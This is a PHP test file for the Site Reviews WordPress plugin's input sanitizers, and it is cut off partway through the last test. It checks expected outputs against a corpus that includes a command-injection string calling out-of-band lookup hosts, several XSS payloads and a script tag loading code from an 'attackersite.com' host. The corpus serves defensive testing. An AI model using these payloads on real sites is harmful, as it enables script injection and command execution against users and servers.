<?php

use GeminiLabs\SiteReviews\Helpers\Str;
use GeminiLabs\SiteReviews\Modules\Sanitizer;
use GeminiLabs\SiteReviews\Modules\Sanitizers\ArraySanitizer;
use GeminiLabs\SiteReviews\Modules\Sanitizers\SanitizeAttrStyle;
use GeminiLabs\SiteReviews\Modules\Sanitizers\SanitizeConditions;
use GeminiLabs\SiteReviews\Modules\Sanitizers\SanitizeTextPlain;
use GeminiLabs\SiteReviews\Modules\Sanitizers\StringSanitizer;

use function GeminiLabs\SiteReviews\Tests\createPosts;
use function GeminiLabs\SiteReviews\Tests\createTerms;
use function GeminiLabs\SiteReviews\Tests\createUserAndGet;
use function GeminiLabs\SiteReviews\Tests\createUsers;
use function GeminiLabs\SiteReviews\Tests\rewritePostContentLinks;

uses()->group('plugin');

test('sanitize array consolidate', function () {
    $sanitized = sanitizeValues('array-consolidate');
    expect($sanitized)->toBe([
        [],
        [],
        ['1'],
        ['a' => false],
        [13],
        [0],
        ['1' => 13],
        ['b' => true],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
    ]);
});

test('sanitize array int', function () {
    $sanitized = sanitizeValues('array-int');
    expect($sanitized)->toBe([
        [],
        [],
        [1],
        [],
        [13],
        [],
        [13],
        [],
        [],
        [],
        [],
        [],
        [],
        [1989],
        [],
        [],
        [2020],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
    ]);
});

test('sanitize array string', function () {
    $sanitized = sanitizeValues('array-string');
    expect($sanitized)->toBe([
        [],
        ['abc'],
        ['1'],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        ['var x = 23;'],
        ['This is a title!'],
        [";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))"],
        ['June 13', '1989'],
        ['03-12-2020'],
        ['0-0-2020'],
        ['2020'],
        ['李祖阳 xx xx'],
        ['#ax+dex(tomorrow) $200 200% @peter'],
        ['this is true'],
        ['single-review full-width" onmouseover="alert(69)'],
        ['matt@wordpress.org'],
        ['https//wordpress.org'],
        ['wordpress.org'],
        ['www.wordpress.org'],
        ['https://wordpress.org'],
        ['-1'],
        ['Hello this is a link and a link'],
        ['img src=x onerror=alert(55)>'],
        ['script src=https://attackersite.com/test.js>'],
        ['img src=x alert(55)>'],
        ['&lt;script src=https://attackersite.com/test.js&gt;'],
        ['&lt;iframe src=javascript:alert(1)&gt;'],
        ['&lt;p title=" /noscript>style onload= alert(document.domain)//"> *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} /style>'],
        ['&amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;gt;'],
        ['&amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;gt;'],
    ]);
});

test('sanitize attr', function () {
    $sanitized = sanitizeValues('attr');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        '&lt;script&gt;var x = 23;&lt;/script&gt;',
        "&lt;h3&gt;This is a\n title!&lt;/h3&gt;",
        ';(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname(&#039;hissstgxwgukmocpc5c80.me&#039;))',
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width&quot; onmouseover=&quot;alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        '&lt;div&gt;&lt;span&gt;&lt;a id=&quot;xxx&quot; href=&quot;https://apple.com&quot; title=&quot;hello&quot; target=&quot;_blank&quot;&gt;&lt;span&gt;Hello&lt;/span&gt;&lt;/a&gt; this is &lt;em&gt;a link&lt;/em&gt; and a &lt;strong&gt;link&lt;/strong&gt;&lt;/span&gt;&lt;/div&gt;&lt;ul&gt;&lt;li&gt;&lt;/li&gt;&lt;/ul&gt;',
        '&lt;img sr&lt;img src=&quot;x&quot;&gt;c=x onerror=alert(55)&gt;',
        '&lt;script sr&lt;img src=&quot;x&quot;&gt;c=https://attackersite.com/test.js&gt;',
        '&lt;img src=x alert(55)&gt;',
        '&amp;lt;script src=https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src=javascript:alert(1)&amp;gt;',
        '&lt;noscript&gt; &amp;lt;p title=&quot; &lt;/noscript&gt;&lt;style onload= alert(document.domain)//&quot;&gt; *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} &lt;/style&gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
    ]);
});

test('sanitize attr class', function () {
    $sanitized = sanitizeValues('attr-class');
    expect($sanitized)->toBe([
        '',
        'abc',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        'script scriptvar x',
        'a h3This is titleh3',
        '-e gethostbynamehissstgxwgukmocpc5c80me hit-gx_wgukmocpc5c8ddddcomperl nslookup',
        'June',
        '-12-2020',
        '-0-2020',
        '',
        'xx',
        'axdextomorrow peter',
        'is this true',
        'full-width onmouseoveralert69 single-review',
        'mattwordpressorg',
        'httpswordpressorg',
        'wordpressorg',
        'wwwwordpressorg',
        'https:wordpressorg',
        '-1',
        'a and divspana ema hrefhttps:applecom idxxx is linkem stronglinkstrongspandivulliliul target_blankspanHellospana this titlehello',
        'img onerroralert55 srcxcx srimg',
        'script srcxchttps:attackersitecomtestjs srimg',
        'alert55gt ltimg srcx',
        'ampltscript srchttps:attackersitecomtestjsampgt',
        'ampltiframe srcjavascript:alert1ampgt',
        'alertdocumentdomainquotgt allcolorall:allf78fb3all ampltp ltnoscriptgtltstyle ltstylegt noscript onload title',
        'ampampampampampampampampltimg ooooonerrornerrornerrornerrornerroralertXSS-Imgampampampampampampampampgt src',
        'ampampampampampampampampltiframe srcjavascript:alertXSS-iFrameampampampampampampampampgt',
    ]);
});

test('sanitize attr style', function () {
    $values = sanitizerTestValues();
    $values[] = 'background-image: url(https://apple.com/image.jpg);';
    $values[] = 'color:red';
    $values[] = 'color:red;';
    $values[] = 'color: red; margin:0';
    $values[] = 'color: #000';
    $values[] = 'color: #000;margin';
    $values[] = 'color: #000 !important;';
    $sanitized = sanitizeValues('attr-style', $values);
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        'background-image:url(https://apple.com/image.jpg);',
        'color:red;',
        'color:red;',
        'color:red;margin:0;',
        'color:#000;',
        'color:#000;',
        'color:#000 !important;',
    ]);
});

test('sanitize color', function () {
    $values = sanitizerTestValues();
    $values[] = '#';
    $values[] = '#1';
    $values[] = '#11';
    $values[] = '#111';
    $values[] = 'rgb()';
    $values[] = 'rgb(0 0 0)';
    $values[] = 'rgb(0,0,0)';
    $values[] = 'rgba(0,0,0)';
    $values[] = 'rgba(0,0,0,99)';
    $values[] = 'rgba(0 0 0 / .2)';
    $values[] = 'rgba(0,0,0,1)';
    $sanitized = sanitizeValues('color', $values);
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '#111',
        '',
        '',
        'rgb(0,0,0)',
        '',
        '',
        '',
        'rgba(0,0,0,1)',
    ]);
});

test('sanitize date', function () {
    $sanitized = sanitizeValues('date');
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '1989-06-13 00:00:00',
        '2020-12-03 00:00:00',
        '2019-11-30 00:00:00',
        wp_date('Y-m-d H:i:s', strtotime('2020')),
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        wp_date('Y-m-d H:i:s', strtotime('-1')),
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
    ]);
    $sanitized = sanitizeValues('date:Y-m-d');
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '1989-06-13',
        '2020-12-03',
        '2019-11-30',
        wp_date('Y-m-d', strtotime('2020')),
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        wp_date('Y-m-d', strtotime('-1')),
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
    ]);
});

test('sanitize email', function () {
    $sanitized = sanitizeValues('email');
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        'matt@wordpress.org',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
    ]);
});

test('sanitize id', function () {
    $sanitized = sanitizeValues('id');
    expect($sanitized)->toBe([
        '',
        'abc',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        'varx23',
        'thisisatitle',
        'nslookuphit-gx_wgukmocpc5c8ddddc',
        'june131989',
        '-12-2020',
        '-0-2020',
        '',
        'xxxx',
        'axdextomorrow200200peter',
        'thisistrue',
        'single-reviewfull-widthonmouseov',
        'mattwordpressorg',
        'httpswordpressorg',
        'wordpressorg',
        'wwwwordpressorg',
        'httpswordpressorg',
        '-1',
        'hellothisisalinkandalink',
        'imgsrcxonerroralert55',
        'scriptsrchttpsattackersitecomtes',
        'imgsrcxalert55',
        'ltscriptsrchttpsattackersitecomt',
        'ltiframesrcjavascriptalert1gt',
        'ltptitlenoscriptstyleonloadalert',
        'ampampampampampampampltimgsrcooo',
        'ampampampampampampampltiframesrc',
    ]);
});

test('sanitize id unique', function () {
    $sanitized = glsr(Sanitizer::class)->sanitizeIdUnique('', 'form_');
    expect($sanitized)->toMatch('/form_([a-z0-9]{8})/');
    $sanitized = sanitizeValues('id-unique');
    $pattern = '/glsr_([a-z0-9]{8})/';
    expect($sanitized[0])->toMatch($pattern);
    expect($sanitized[1])->toBe('abc');
    expect($sanitized[2])->toMatch($pattern);
    expect($sanitized[3])->toMatch($pattern);
    expect($sanitized[4])->toMatch($pattern);
    expect($sanitized[5])->toMatch($pattern);
    expect($sanitized[6])->toMatch($pattern);
    expect($sanitized[7])->toMatch($pattern);
    expect($sanitized[8])->toMatch($pattern);
    expect($sanitized[9])->toMatch($pattern);
    expect($sanitized[10])->toBe('varx23');
    expect($sanitized[11])->toBe('thisisatitle');
    expect($sanitized[12])->toBe('nslookuphit-gx_wgukmocpc5c8ddddc');
    expect($sanitized[13])->toBe('june131989');
    expect($sanitized[14])->toBe('-12-2020');
    expect($sanitized[15])->toBe('-0-2020');
    expect($sanitized[16])->toMatch($pattern);
    expect($sanitized[17])->toBe('xxxx');
    expect($sanitized[18])->toBe('axdextomorrow200200peter');
    expect($sanitized[19])->toBe('thisistrue');
    expect($sanitized[20])->toBe('single-reviewfull-widthonmouseov');
    expect($sanitized[21])->toBe('mattwordpressorg');
    expect($sanitized[22])->toBe('httpswordpressorg');
    expect($sanitized[23])->toBe('wordpressorg');
    expect($sanitized[24])->toBe('wwwwordpressorg');
    expect($sanitized[25])->toBe('httpswordpressorg');
    expect($sanitized[26])->toBe('-1');
    expect($sanitized[27])->toBe('hellothisisalinkandalink');
    expect($sanitized[28])->toBe('imgsrcxonerroralert55');
    expect($sanitized[29])->toBe('scriptsrchttpsattackersitecomtes');
    expect($sanitized[30])->toBe('imgsrcxalert55');
    expect($sanitized[31])->toBe('ltscriptsrchttpsattackersitecomt');
    expect($sanitized[32])->toBe('ltiframesrcjavascriptalert1gt');
    expect($sanitized[33])->toBe('ltptitlenoscriptstyleonloadalert');
    expect($sanitized[34])->toBe('ampampampampampampampltimgsrcooo');
    expect($sanitized[35])->toBe('ampampampampampampampltiframesrc');
});

test('sanitize ip address', function () {
    $values = sanitizerTestValues();
    $values[] = '127*';
    $values[] = '127.*';
    $values[] = '127.0.*';
    $values[] = '127.0.0.*';
    $values[] = '127.0.0.1';
    $values[] = '103.21.244.0/22';
    $values[] = '2400:cb00';
    $values[] = '2400:cb00::';
    $values[] = '2400:cb00::/32';
    $sanitized = sanitizeValues('ip-address', $values);
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '127.0.0.1',
        '',
        '',
        '2400:cb00::',
        '',
    ]);
});

test('sanitize json', function () {
    $sanitized = sanitizeValues('json');
    expect($sanitized)->toBe([
        [],
        [],
        ['1'],
        ['a' => false],
        [13],
        [0],
        [1 => 13],
        ['b' => true],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
        [],
    ]);
});

test('a JSON value is parsed as it was sent and decoded only when that fails', function () {
    $sanitize = fn (string $value) => glsr(Sanitizer::class)->sanitizeJson($value);
    expect($sanitize('{"caption":"He said &quot;hi&quot;","id":5}'))->toBe(['caption' => 'He said &quot;hi&quot;', 'id' => 5])
        ->and($sanitize('{"caption":"5 &lt; 6 &amp;lt; 7"}'))->toBe(['caption' => '5 &lt; 6 &amp;lt; 7'])
        ->and($sanitize('{&quot;caption&quot;:&quot;Tom &amp;amp; Jerry&quot;,&quot;id&quot;:5}'))->toBe(['caption' => 'Tom & Jerry', 'id' => 5]) // sent encoded
        ->and($sanitize('not JSON'))->toBe([]);
});

test('sanitize key', function () {
    $sanitized = sanitizeValues('key');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'varx23',
        'thisisatitle',
        'nslookuphit_gx_wgukmocpc5c8ddddc',
        'june131989',
        '03_12_2020',
        '0_0_2020',
        '2020',
        'xxxx',
        'axdextomorrow200200peter',
        'thisistrue',
        'single_reviewfull_widthonmouseov',
        'mattwordpressorg',
        'httpswordpressorg',
        'wordpressorg',
        'wwwwordpressorg',
        'httpswordpressorg',
        '_1',
        'hellothisisalinkandalink',
        'imgsrcxonerroralert55',
        'scriptsrchttpsattackersitecomtes',
        'imgsrcxalert55',
        'ltscriptsrchttpsattackersitecomt',
        'ltiframesrcjavascriptalert1gt',
        'ltptitlenoscriptstyleonloadalert',
        'ampampampampampampampltimgsrcooo',
        'ampampampampampampampltiframesrc',
    ]);
});

test('sanitize max', function () {
    $sanitized = sanitizeValues('max:21');
    expect($sanitized)->toBe([
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        1,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        21,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        -1,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
    ]);
});

test('sanitize min', function () {
    $sanitized = sanitizeValues('min:13');
    expect($sanitized)->toBe([
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        2020,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
        13,
    ]);
});

test('sanitize min max', function () {
    $sanitized = sanitizeValues('min:3|max:50');
    expect($sanitized)->toBe([
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        50,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
        3,
    ]);
});

test('sanitize name', function () {
    $sanitized = sanitizeValues('name');
    expect($sanitized)->toBe([
        '',
        'abc',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        'varx',
        'thisisatitle',
        'nslookuphit-gx_wgukmocpccddddcomperl-egethostbynamehissstgxwgukmocpccme',
        'june',
        '',
        '',
        '',
        'xxxx',
        'axdextomorrowpeter',
        'thisistrue',
        'single-reviewfull-widthonmouseoveralert',
        'mattwordpressorg',
        'httpswordpressorg',
        'wordpressorg',
        'wwwwordpressorg',
        'httpswordpressorg',
        '',
        'hellothisisalinkandalink',
        'imgsrcxonerroralert',
        'scriptsrchttpsattackersitecomtestjs',
        'imgsrcxalert',
        'ltscriptsrchttpsattackersitecomtestjsgt',
        'ltiframesrcjavascriptalertgt',
        'ltptitlenoscriptstyleonloadalertdocumentdomainallcolorallallffb', // cut at 100 characters
        'ampampampampampampampltimgsrcooooonerrornerrornerrornerrornerroralertxss-imgamp',
        'ampampampampampampampltiframesrcjavascriptalertxss-iframeampampampampampampamp',
    ]);
});

test('sanitize numeric', function () {
    $sanitized = sanitizeValues('numeric');
    expect($sanitized)->toBe([
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '2020',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '-1',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
        '',
    ]);
});

test('sanitize post ids', function () {
    // The shared corpus is the wrong input for this sanitizer: it contains ['1'], and whether that
    // sanitizes to [1] or [] depends on whether post ID 1 exists — which it does on a real install
    // (Hello world). So this test states its own inputs, each with a single right answer.
    $posts = createPosts(2);
    $sanitized = sanitizeValues('post-ids', [
        '',                                   // nothing
        'abc',                                // not an id
        '<script>var x = 23;</script>',       // junk
        $posts[0],                            // a single id
        $posts,                               // an array of ids
        implode(',', $posts),                 // a comma-separated list of ids
        [999999001, 999999002, 999999003],    // ids that cannot exist
        [$posts[0], $posts[0], $posts[1]],    // duplicates are collapsed
    ]);
    expect($sanitized)->toBe([
        [],
        [],
        [],
        [$posts[0]],
        $posts,
        $posts,
        [],
        $posts,
    ]);
});

test('a list of ids reads a comma-separated entry as several ids', function () {
    // Form fields that share a name arrive as a list, and one of them may hold several ids.
    $posts = createPosts(3);
    $terms = createTerms(3, ['taxonomy' => glsr()->taxonomy]);
    createUsers(3);
    $users = array_slice(array_map('intval', get_users(['fields' => 'ID'])), 0, 3);
    $list = fn (array $ids) => [[$ids[0], "{$ids[1]},{$ids[2]}"]];

    expect(sanitizeValues('post-ids', $list($posts)))->toBe([$posts])
        ->and(sanitizeValues('term-ids', $list($terms)))->toBe([$terms])
        ->and(sanitizeValues('user-ids', $list($users)))->toBe([$users]);
});

test('sanitize rating', function () {
    add_filter('site-reviews/const/MAX_RATING', fn () => 5);
    add_filter('site-reviews/const/MIN_RATING', '__return_zero');
    $sanitized = sanitizeValues('rating');
    expect($sanitized)->toBe([
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        1,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        5,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
        0,
    ]);
});

test('sanitize regex', function () {
    $sanitized = sanitizeValues('regex');
    expect(array_filter($sanitized))->toBe([]);
    $sanitized = sanitizeValues('regex:/[^\w\-]/');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'scriptvarx23script',
        'h3Thisisatitleh3',
        'nslookuphit-gx_wgukmocpc5c8ddddcomperl-egethostbynamehissstgxwgukmocpc5c80me',
        'June131989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        'xxxx',
        'axdextomorrow200200peter',
        'thisistrue',
        'single-reviewfull-widthonmouseoveralert69',
        'mattwordpressorg',
        'httpswordpressorg',
        'wordpressorg',
        'wwwwordpressorg',
        'httpswordpressorg',
        '-1',
        'divspanaidxxxhrefhttpsapplecomtitlehellotarget_blankspanHellospanathisisemalinkemandastronglinkstrongspandivulliliul',
        'imgsrimgsrcxcxonerroralert55',
        'scriptsrimgsrcxchttpsattackersitecomtestjs',
        'ltimgsrcxalert55gt',
        'ampltscriptsrchttpsattackersitecomtestjsampgt',
        'ampltiframesrcjavascriptalert1ampgt',
        'noscriptampltptitleltnoscriptgtltstyleonloadalertdocumentdomainquotgtallcolorallallf78fb3allltstylegt',
        'ampampampampampampampampltimgsrcooooonerrornerrornerrornerrornerroralertXSS-Imgampampampampampampampampgt',
        'ampampampampampampampampltiframesrcjavascriptalertXSS-iFrameampampampampampampampampgt',
    ]);
});

test('sanitize slug', function () {
    $sanitized = sanitizeValues('slug');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var-x-23',
        'this-is-a-title',
        'nslookup-hit-gx_wgukmocpc5c8dddd-comperl-e-gethostbynamehissstgxwgukmocpc5c80-me',
        'june-13-1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '%e6%9d%8e%e7%a5%96%e9%98%b3-xx-xx',
        'axdextomorrow-200-200-peter',
        'this-is-true',
        'single-review-full-width-onmouseoveralert69',
        'mattwordpress-org',
        'https-wordpress-org',
        'wordpress-org',
        'www-wordpress-org',
        'https-wordpress-org',
        '1',
        'hello-this-is-a-link-and-a-link',
        'img-srcx-onerroralert55',
        'script-srchttps-attackersite-com-test-js',
        'img-srcx-alert55',
        'script-srchttps-attackersite-com-test-js',
        'iframe-srcjavascriptalert1',
        'p-title-noscriptstyle-onload-alertdocument-domain-all-color-all-all-f78fb3-all-style',
        'ampampampampampampltimg-src-ooooonerrornerrornerrornerrornerroralert-xss-img-ampampampampampampgt',
        'ampampampampampampltiframe-srcjavascriptalert-xss-iframeampampampampampampgt',
    ]);
});

test('sanitize term ids', function () {
    // A term id survives only if it is one of the plugin's own categories. Everything
    // else — a string, an email, a rating, a term id belonging to somebody else's
    // taxonomy — comes back as nothing.
    //
    // The expectation is COMPUTED rather than written out, and that is not fussiness.
    // The shared fixture contains [13] and ['1' => 13], and this test used to assert
    // that neither of them was a category. Term ids come from an AUTO_INCREMENT, and a
    // rolled-back transaction does not rewind it — so which ids createTerms() hands out
    // below depends on the history of the database the suite is run against, and on
    // some of them it hands out 13. Written out by hand, the assertion was not "13 is
    // not a category of ours", it was "this database has been used enough".
    $isCategory = fn ($termId) => !empty(term_exists((int) $termId, glsr()->taxonomy));

    $terms = createTerms(2, ['taxonomy' => glsr()->taxonomy]);
    $strangers = array_values(array_diff([1, 2, 3, 4, 5, 6, 7, 8, 9], $terms));

    $values = sanitizerTestValues();
    $values[] = $terms[0];
    $values[] = $terms;
    $values[] = implode(',', $terms);
    $values[] = $strangers;

    $expected = array_fill(0, count(sanitizerTestValues()), []);
    $expected[4] = $isCategory(13) ? [13] : []; // the fixture's [13]
    $expected[6] = $isCategory(13) ? [13] : []; // the fixture's ['1' => 13]
    $expected[] = [$terms[0]];                  // one id
    $expected[] = $terms;                       // several
    $expected[] = $terms;                       // several, comma separated
    $expected[] = array_values(array_filter($strangers, $isCategory));

    expect(sanitizeValues('term-ids', $values))->toBe($expected);
});

test('sanitize text', function () {
    $sanitized = sanitizeValues('text');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var x = 23;',
        'This is a title!',
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width" onmouseover="alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        'Hello this is a link and a link',
        'img src=x onerror=alert(55)>',
        'script src=https://attackersite.com/test.js>',
        'img src=x alert(55)>',
        '&lt;script src=https://attackersite.com/test.js&gt;',
        '&lt;iframe src=javascript:alert(1)&gt;',
        '&lt;p title=" /noscript>style onload= alert(document.domain)//"> *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} /style>',
        '&amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;gt;',
    ]);
});

test('sanitize text html', function () {
    $sanitized = sanitizeValues('text-html:a');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var x = 23;',
        "This is a\n title!",
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width" onmouseover="alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        '<a href="https://apple.com" title="hello" target="_blank">Hello</a> this is <em>a link</em> and a <strong>link</strong>',
        '&lt;img src=x onerror=alert(55)&gt;',
        '&lt;script src=https://attackersite.com/test.js&gt;',
        '&lt;img src=x alert(55)&gt;',
        '&amp;lt;script src=https://attackersite.com/test.js&amp;gt;',
        '&amp;lt;iframe src=javascript:alert(1)&amp;gt;',
        '&amp;lt;p title=" &lt;/noscript&gt;&lt;style onload= alert(document.domain)//&quot;&gt; *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} &lt;/style&gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;amp;gt;',
    ]);
    $sanitized = sanitizeValues('text-html:a,img');
    expect($sanitized[27])->toBe('<a href="https://apple.com" title="hello" target="_blank">Hello</a> this is <em>a link</em> and a <strong>link</strong>'); // a link keeps href, rel, target and title
    expect($sanitized[28])->toBe('&lt;img sr<img />c=x onerror=alert(55)&gt;'); // a named tag keeps no attribute; the < before it starts no tag
    expect($sanitized[29])->toBe('&lt;script sr<img />c=https://attackersite.com/test.js&gt;');
});

test('sanitize text multiline', function () {
    $sanitized = sanitizeValues('text:multiline');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var x = 23;',
        "This is a\n\ntitle!",
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width" onmouseover="alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
        'Hello this is a link and a link',
        'img src=x onerror=alert(55)>',
        'script src=https://attackersite.com/test.js>',
        'img src=x alert(55)>',
        '&lt;script src=https://attackersite.com/test.js&gt;',
        '&lt;iframe src=javascript:alert(1)&gt;',
        '&lt;p title=" /noscript>style onload= alert(document.domain)//"> *{/*all*/color/*all*/:/*all*/#f78fb3/*all*/;} /style>',
        '&amp;amp;amp;amp;amp;amp;amp;lt;img src ooooonerror=nerror=nerror=nerror=nerror=alert(/XSS-Img/)&amp;amp;amp;amp;amp;amp;amp;gt;',
        '&amp;amp;amp;amp;amp;amp;amp;lt;iframe src=javascript:alert(/XSS-iFrame)&amp;amp;amp;amp;amp;amp;amp;gt;',
    ]);
});

test('sanitize text plain', function () {
    $sanitized = sanitizeValues('text-plain');
    expect($sanitized)->toBe([
        '',
        'abc',
        '1',
        '',
        '13',
        '0',
        '13',
        '',
        '1',
        '',
        'var x = 23;',
        'This is a title!',
        ";(nslookup hit-gx_wgukmocpc5c8dddd.com||perl -e gethostbyname('hissstgxwgukmocpc5c80.me'))",
        'June 13, 1989',
        '03-12-2020',
        '0-0-2020',
        '2020',
        '李祖阳 xx xx',
        '#ax+dex(tomorrow) $200 200% @peter',
        'this is true',
        'single-review full-width" onmouseover="alert(69)',
        'matt@wordpress.org',
        'https//wordpress.org',
        'wordpress.org',
        'www.wordpress.org',
        'https://wordpress.org',
        '-1',
